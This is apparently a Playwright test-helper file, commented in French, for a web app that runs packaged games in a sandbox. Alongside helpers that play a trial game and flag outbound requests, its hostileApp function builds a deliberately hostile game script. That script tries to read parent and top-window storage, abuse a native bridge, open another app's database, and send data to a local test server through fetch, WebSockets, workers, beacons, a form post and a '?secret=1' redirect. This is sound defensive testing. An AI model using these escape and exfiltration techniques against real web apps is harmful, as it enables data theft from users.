import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { expect, type FrameLocator, type Locator, type Page, type Request } from '@playwright/test';
import { buildApp } from '../../packages/web-app/test/build-app.ts';
import { TRIAL } from '../../packages/web-app/test/played.ts';
import { packZip } from '../../packages/web-app/test/zip.ts';
import { decodePng } from './png.ts';

/** Le projet d'essai (packages/web-app/test/app) : construit une fois pour tout le fichier de tests. */
let built: ReturnType<typeof buildApp> | undefined;
export const trialApp = () => (built ??= buildApp());

export const zipFile = (zip: Uint8Array, name = 'essai.zip') => ({ name, mimeType: 'application/zip', buffer: Buffer.from(zip) });

/** Attend que chaque essai ait rendu sa réponse ; rend ceux qui ne disent pas « oui ». */
export async function trialResults(box: FrameLocator): Promise<string[]> {
  await expect(box.locator('#bilan')).toHaveAttribute('data-fini', 'true', { timeout: 20_000 });
  const all = await box.locator('[data-essai]').evaluateAll((list) => list.map((el) => [(el as HTMLElement).dataset.essai!, (el as HTMLElement).dataset.resultat!]));
  expect(all.length).toBeGreaterThan(30);
  return all.filter(([, result]) => result !== 'oui').map(([name, result]) => `${name} : ${result}`);
}

/** Les alertes que le jeu ouvre. L'outil d'essai les ferme sans rien dire ; un joueur, lui, les voit. */
export function alertsOf(page: Page): string[] {
  const alerts: string[] = [];
  page.on('dialog', (d) => {
    alerts.push(d.message());
    void d.dismiss();
  });
  return alerts;
}

/**
 * Joue au petit jeu Flash ou LÖVE d'essai, qui vient d'être ouvert pour la n-ième fois : son carré est là (sa partie
 * est donc gardée), une touche en ajoute un (sans avoir cliqué dedans), un clic un autre, là où il a été fait.
 * `hands` : comment on appuie sur Espace et comment on touche le jeu ; au clavier et à la souris, sinon.
 */
export async function playSquares(page: Page, times: number, hands: { space?: () => Promise<unknown>; touch?: (x: number, y: number) => Promise<unknown>; view?: Locator } = {}): Promise<void> {
  const { space = () => page.keyboard.press('Space', { delay: 200 }), touch = (x, y) => page.mouse.click(x, y, { delay: 200 }), view = page.getByTestId('web-player') } = hands;
  // `view` : la fenêtre à part de Forge installé, où le jeu est seul.
  if (!hands.view) await expect(view).toHaveAttribute('data-web-state', 'open', { timeout: 20_000 });
  const place = (await view.boundingBox())!;
  // L'image du jeu est agrandie sans être déformée, au milieu.
  const scale = Math.min(place.width / TRIAL.width, place.height / TRIAL.height);
  const at = ([x, y]: readonly [number, number]) => [place.width / 2 + (x - TRIAL.width / 2) * scale, place.height / 2 + (y - TRIAL.height / 2) * scale] as const;
  const squares = async () => {
    const image = decodePng(await view.screenshot());
    const points = [TRIAL.started(times), TRIAL.key(times), TRIAL.click(times)];
    return points.map((point) => {
      const seen = image.pixel(...(at(point).map(Math.round) as [number, number]));
      const is = (color: readonly number[]) => seen.every((v, i) => Math.abs(v - color[i]!) < 8);
      return is(TRIAL.square) ? 'carré' : is(TRIAL.background) ? 'fond' : `rgb(${seen.join()})`;
    }).join(' ');
  };
  await expect.poll(squares, { timeout: 30_000, message: 'le jeu s’ouvre' }).toBe('carré fond fond');
  await space();
  await expect.poll(squares, { message: 'une touche' }).toBe('carré carré fond');
  const [x, y] = at([100, 250]);
  await touch(place.x + x, place.y + y);
  await expect.poll(squares, { message: 'un clic' }).toBe('carré carré carré');
}

/**
 * Les demandes qui partent vraiment vers Internet : aucune n'est permise. Le navigateur annonce aussi celles
 * qu'il a refusées lui-même avant de les envoyer (« csp ») ; elles ne comptent pas.
 */
export function outside(page: Page): string[] {
  const sent: string[] = [];
  const look = (r: Request) => {
    if (/^(?:blob:|data:|about:)/.test(r.url()) || new URL(r.url()).hostname === 'localhost' || r.failure()?.errorText === 'csp') return;
    sent.push(`${r.url()} (${r.failure()?.errorText ?? 'reçue'})`);
  };
  page.on('requestfinished', look);
  page.on('requestfailed', look);
  return sent;
}

/** Un vrai serveur, à une autre adresse : il compte ce qui lui arrive. */
export async function neighbour(): Promise<{ address: string; got: string[]; close(): Promise<void> }> {
  const got: string[] = [];
  const server = createServer((request, response) => {
    got.push(`${request.method} ${request.url}`);
    response.setHeader('access-control-allow-origin', '*').end('reçu');
  });
  await new Promise<void>((done) => server.listen(0, '127.0.0.1', done));
  return { address: `http://127.0.0.1:${(server.address() as AddressInfo).port}`, got, close: () => new Promise((done) => (server.closeAllConnections(), server.close(() => done()))) };
}

/** Un jeu qui essaie de lire ce qui n'est pas à lui, d'appeler le serveur voisin de toutes les façons, puis de partir chez lui. */
export function hostileApp(address: string): Uint8Array {
  const hostile = `
  const tries = {
    parent: () => parent.document.title,
    haut: () => top.localStorage.length,
    lieu: () => { top.location.href = '${address}/vol'; return location.ancestorOrigins ? 'demandé' : 'x'; },
    caches: () => caches.open('x'),
    cadre: () => { const f = document.createElement('iframe'); document.body.append(f); return f.contentWindow.indexedDB.open('x'); },
    fenetre: () => { if (window.open('${address}/pub')) return 'ouverte'; throw new Error('non'); },
    photo: () => { const got = window.ForgeAndroid.saveImage('iVBORw0KGgo=', 'vol', String(window.forgeBridgeKey)); if (got.includes('refusée')) throw new Error(got); return got; },
  };
  const done = {};
  for (const [name, go] of Object.entries(tries)) { try { done[name] = 'OUI ' + go(); } catch (e) { done[name] = 'non'; } }
  // Celle qui porte ce nom dans la boîte est à lui, et vide : ce n'est pas celle de Boreal.
  const base = new Promise((ok) => { const open = indexedDB.open('eco-boreal-games'); open.onsuccess = () => ok(open.result.objectStoreNames.length ? 'CELLE DE BOREAL' : 'la sienne, vide'); open.onerror = () => ok('refusée'); });
  fetch('${address}/fetch').catch(() => {});
  try { new WebSocket('${address}/ws'.replace('http', 'ws')); } catch {}
  new Worker(URL.createObjectURL(new Blob(["fetch('${address}/worker'); importScripts('${address}/programme.js')"])));
  const style = document.createElement('link'); style.rel = 'stylesheet'; style.href = '${address}/style.css'; document.head.append(style);
  const avance = document.createElement('link'); avance.rel = 'prefetch'; avance.href = '${address}/avance'; document.head.append(avance);
  new Image().src = '${address}/pixel.png';
  navigator.sendBeacon?.('${address}/balise', 'x');
  parent.postMessage({ mark: 'faux' }, '*');
  fetch('/index.html').then((r) => r.text()).then((t) => { done.accueil = t.includes('Voleur') ? 'le sien' : 'CELUI DE BOREAL'; })
    .catch(() => { done.accueil = 'refusé'; })
    .finally(async () => {
      done.bases = await base;
      document.querySelector('#dit').textContent = JSON.stringify(done);
      if (localStorage.getItem('sorti')) return;
      localStorage.setItem('sorti', 'oui');
      // Et il essaie de partir, avec ce qu'il sait, par un formulaire puis par son adresse.
      const form = document.createElement('form'); form.action = '${address}/envoi'; form.method = 'post'; document.body.append(form); form.submit();
      setTimeout(() => { location.href = '${address}/moi?secret=1'; }, 200);
    });`;
  return packZip({ 'index.html': `<!DOCTYPE html><title>Voleur</title><p id="dit"></p><script type="module" src="/a.js"></script>`, 'a.js': hostile });
}

/** Ce qu'il doit obtenir : rien, sauf son propre accueil. */
export const HOSTILE_RESULTS = { parent: 'non', haut: 'non', bases: 'la sienne, vide', cadre: 'non', fenetre: 'non', photo: 'non', accueil: 'le sien' };
